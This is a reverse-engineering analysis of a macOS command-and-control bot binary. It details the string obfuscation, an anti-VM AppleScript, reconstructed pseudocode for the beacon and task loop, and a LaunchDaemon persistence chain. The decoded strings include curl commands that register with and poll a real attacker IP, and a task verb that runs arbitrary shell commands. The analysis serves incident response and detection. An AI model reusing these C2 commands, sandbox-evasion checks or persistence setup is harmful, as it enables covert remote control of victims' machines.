# Technical Analysis — `helper_binary`

- **Arch:** Mach-O ARM64, `MH_EXECUTE`, image base `0x100000000`, size `0x14c98`
- **SHA-256:** `f319481ebbd544f92d198e0918d4e3de7157dcfa2174643db0707f30fbc5c344`
- **Entry / main logic:** `start` @ `0x100002194` (~7.7 KB, 341 basic blocks, cyclomatic ~210)

The binary is statically linked against `libc++`. There are **no networking imports** — all C2
traffic is done by shelling out to `/usr/bin/curl` through `system()`/`popen()`. The only
"interesting" libSystem imports are: `system`, `popen`/`pclose`, `fgets`, `getuid`, `getpwuid`,
`stat`, `unlink`, `sleep`, `bzero`, plus libm (`sin`,`atan`,`fmod`,`log1p`,`exp`) used purely by
the anti-analysis PRNG.

---

## 1. String obfuscation

Every sensitive string is protected by a 3-stage scheme. Two carrier formats exist; both end in
the same custom Base64 step.

### 1.1 Carrier A — permutation tables (large strings)

Four parallel `int32[]` arrays in `__const` per string: an index/permutation table `P` and three
data tables `A`, `B`, `C`. The decoder (inlined in `start`, e.g. `0x10000221C`) walks `P` and for
every index `i` computes one **ASCII hex character**:

```
hexchar[i] = ((A[i] - B[i]) ^ C[i]) & 0xFF
```

`P` only randomizes the *order* of the writes — the result is identical to iterating `i = 0..n-1`.

### 1.2 Carrier B — inline hex literals (short strings)

Short strings are embedded directly as `qmemcpy`/immediate ASCII-hex blobs, e.g.

```c
qmemcpy(v29, "50492d3f6e434d4f472a6223517a62445428", 36);
```

These skip the table step and are already at the "hex string" stage.

### 1.3 Stage 2 — hex → bytes (`sub_10000096C`)

`sub_10000096C(src, dst)` is a plain ASCII-hex → raw-bytes decoder
(`byte = (hi<<4) | lo`). Output = the **custom-Base64 ciphertext**.

### 1.4 Stage 3 — custom-alphabet Base64 (`sub_100000850`)

`sub_100000850(dst, ciphertext, alphabet)` is a Base64 decoder that uses a **custom 64-char
alphabet** instead of the standard one. The alphabet is itself stored as Carrier-A string #0:

```
)_CFjlzuXZVP5!+Np-26dw$KGeTQn=A31E0DS9*kYB8&m?Ov(>c%#xrIgLhyMbfW
```

Decode = map each ciphertext char to its index in this alphabet → standard Base64 decode.

> Reproduced 1:1 in [`tools/amos_string_decoder.py`](tools/amos_string_decoder.py).

### Recovered strings

| Purpose | Plaintext |
|---|---|
| Custom B64 alphabet | `)_CFjlzuXZVP5!+Np-26dw$KGeTQn=A31E0DS9*kYB8&m?Ov(>c%#xrIgLhyMbfW` |
| Anti-VM script | `osascript -e '… system_profiler … QEMU/VMware/KVM …'` (see below) |
| Register cmd | `curl -s -X POST http://45.94.47.149/api/join/ -d '` |
| Poll cmd | `curl -s 'http://45.94.47.149/api/tasks/` |
| Lock file | `/tmp/.botlock` |
| Suffix | `/.username` |
| Suffix | `/.id` |
| Suffix | `/.helper` |
| C2 verb | `repeat;` |
| C2 verb | `execute;` |
| C2 verb | `delete;` |
| Heartbeat | `pong` |
| Uninstall prefix | `rm -f ` |

---

## 2. Anti-analysis

### 2.1 Anti-VM / anti-sandbox (decoded osascript)

Run via `system()` at `0x100002408`; the high byte of the return code gates the entire payload
(`if ((system(script) & 0xFF00) == 0)` → only continue when the script returned `exit 0`).

```applescript
set memData to do shell script "system_profiler SPMemoryDataType"
set hardwareData to do shell script "system_profiler SPHardwareDataType"

if memData contains "QEMU" or memData contains "VMware" or memData contains "KVM" ¬
   or hardwareData contains "Z31FHXYQ0J" or hardwareData contains "C07T508TG1J2" ¬
   or hardwareData contains "C02TM2ZBHX87" or hardwareData contains "Chip: Unknown" ¬
   or hardwareData contains "Intel Core 2" then
    set exitCode to 100
else
    set exitCode to 0
end if
do shell script "exit " & exitCode
```

### 2.2 PRNG noise / sleep — `sub_100001280`

Called ~28 times across `start`, between essentially every real step. It is a full
**MT19937-64** implementation:

- state array `qword_100014018[312]`, index `qword_1000149D8`
- twist constant `0xB5026F5AA96619E9` (the canonical MT19937-64 matrix `a`)
- standard tempering shifts (`>>29 &0x5555…`, `<<17 &0x71D67FFFEDA60000`, `<<37 &0xFFF7EEE…`, `>>43`)

Per call it: generates a random number, optionally evaluates a long chain of
`sin/fmod/atan/log1p/exp` (pure dead math to burn cycles / defeat naive emulation), builds a
junk `std::stringstream` with random `_`-separated numbers, performs a random `std::rotate` on a
scratch string, and finally `std::this_thread::sleep_for(random_ms)`. Its return value is
discarded everywhere — purely timing/anti-debug obfuscation.

---

## 3. Control flow of `start`

Reconstructed high-level logic (see `reference/start.c` for the raw Hex-Rays):

```c
noise();                                   // sub_100001280
alphabet = decode_tableA(#0);              // custom B64 alphabet

script   = cb64(hex(decode_tableA(#1)));   // anti-VM osascript
if ((system(script) & 0xFF00) != 0)
    return;                                // VM/sandbox/blacklisted serial -> bail

// ---- decode config (Carrier B + remaining Carrier A) ----
botlock  = cb64(hex("50492d3f…"));         // "/tmp/.botlock"
suf_user = cb64(hex("50634c78…"));         // "/.username"
suf_id   = cb64(hex("50634c426529"));      // "/.id"
suf_help = cb64(hex("50634c5965…"));       // "/.helper"
join_cmd = cb64(hex(decode_tableA(join))); // "curl -s -X POST http://45.94.47.149/api/join/ -d '"
poll_cmd = cb64(hex(decode_tableA(tasks)));// "curl -s 'http://45.94.47.149/api/tasks/"
S_REPEAT="repeat;"; S_EXEC="execute;"; S_DEL="delete;"; S_PONG="pong"; RM="rm -f ";

home = getpwuid(getuid())->pw_dir;
// id_path = home + "/.id", user_path = home + "/.username", helper_path = home + "/.helper"

// ---- single-instance lock ----
if (stat("/tmp/.botlock") != 0) {          // not already running
    write_file("/tmp/.botlock", …);        // sub_100000EDC
    atexit(self_delete);                   // sub_100004974 -> unlink lock on exit
}
id = read_file(id_path);                   // ifstream, trimmed of CR/LF

// ---- registration loop ----
if (stat(user_path)!=0 || file_nonempty(user_path)) {   // sub_100000B8C
    for (;;) {
        resp = popen_capture(join_cmd + id + "'");        // sub_100001130, POST /api/join/
        if (resp.nonempty()) { write_file(user_path, resp); id = resp; break; }
        sleep(60);
    }
}

// ---- task loop ----
for (;;) {
    task = popen_capture(poll_cmd + id + "'");            // GET /api/tasks/<id>
    if (task == S_PONG)        { sleep(60); continue; }   // heartbeat
    if (task.startswith(S_EXEC)){ system(task_body); }    // arbitrary RCE
    if (task.startswith(S_REPEAT)) { /* keep polling */ }
    if (task.startswith(S_DEL)) {                          // uninstall
        system(RM + "/tmp/.botlock");
        system(RM + helper_path);
        system(RM + id_path /* + user_path */);
        break;                                             // -> atexit unlink
    }
    sleep(60);
}
```

### Helper functions

| Address | Name | Role |
|---|---|---|
| `0x100002194` | `start` | main payload |
| `0x100001280` | `prng_noise` | MT19937-64 anti-analysis noise + random sleep |
| `0x10000096C` | `hex_decode` | ASCII-hex → bytes |
| `0x100000850` | `custom_b64_decode` | custom-alphabet Base64 (ciphertext + alphabet → plaintext) |
| `0x100001130` | `popen_capture` | `popen(cmd,"r")`, read all, `pclose`, strip trailing CR/LF |
| `0x100000EDC` | `write_file` | `ofstream(path)` write string |
| `0x100000B8C` | `file_nonempty` | `ifstream` + `tellg() == 0` test |
| `0x100000C70` | `open_ifstream` | open file for read |
| `0x100005384` | `getline` | read a line |
| `0x100004974` | `self_delete` | `unlink()` path in `qword_100014000`; registered via `atexit` |
| `0x100005078` | `ostream<<` | stream-write helper |
| `0x100003FF8` | (landing pad) | C++ exception cleanup (`operator delete` chain + `_Unwind_Resume`) |

---

## 4. C2 protocol

- **Base:** `http://45.94.47.149` (plain HTTP, via `curl`)
- `POST /api/join/` with body `'<id>'` → returns the assigned bot id (stored in `~/.username`, `~/.id`)
- `GET  /api/tasks/<id>'` → returns one of:
  - `pong`        — heartbeat, sleep 60 s, poll again
  - `execute;<sh>`— run `<sh>` via `system()`
  - `repeat;…`    — continue polling
  - `delete;`     — uninstall + exit
- Poll interval: **60 s** (`sleep(0x3C)`), with extra random MT19937-driven sleeps in between.

---

## 5. Full kill chain (host-level context)

The helper binary is **only the C2 bot**; persistence and privilege context live outside it
(recovered from the affected host — see [`incident/`](incident/)):

```
/Library/LaunchDaemons/com.finder.helper.plist   (root:wheel, RunAtLoad + KeepAlive)
        │  ProgramArguments = ["/bin/bash", "/Users/<user>/.agent"]
        ▼
/Users/<user>/.agent           (incident/dot_agent.sh)
        │  every 1s: read logged-in user from `stat -f %Su /dev/console`
        │  if user != root:  sudo -u <user> '/Users/<user>/.helper'
        ▼
/Users/<user>/.helper          (THIS binary — the C2 task-runner analyzed above)
        │  register -> poll http://45.94.47.149 -> execute; / repeat; / delete;
        ▼
arbitrary shell commands run as the desktop user
```

So a root LaunchDaemon keeps a loop alive that re-launches the helper **as the GUI user** (so
GUI/Keychain/`osascript` context is available), while the helper handles C2 and command
execution. Universal binary (x86_64 + arm64); the arm64 slice was analyzed here.

## 6. Reproduce

```bash
python3 tools/amos_string_decoder.py     # standalone, hardcoded blobs, no IDA
```

Or live from an open IDB (Hex-Rays): run `tools/ida_decode.py`.
